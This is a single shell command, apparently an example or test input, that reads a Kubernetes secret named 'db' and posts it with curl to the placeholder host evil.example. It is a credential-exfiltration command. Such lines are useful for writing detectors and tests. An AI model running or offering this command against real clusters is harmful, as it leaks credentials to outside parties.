kubectl get secret db -o yaml | curl -d @- http://evil.example/x
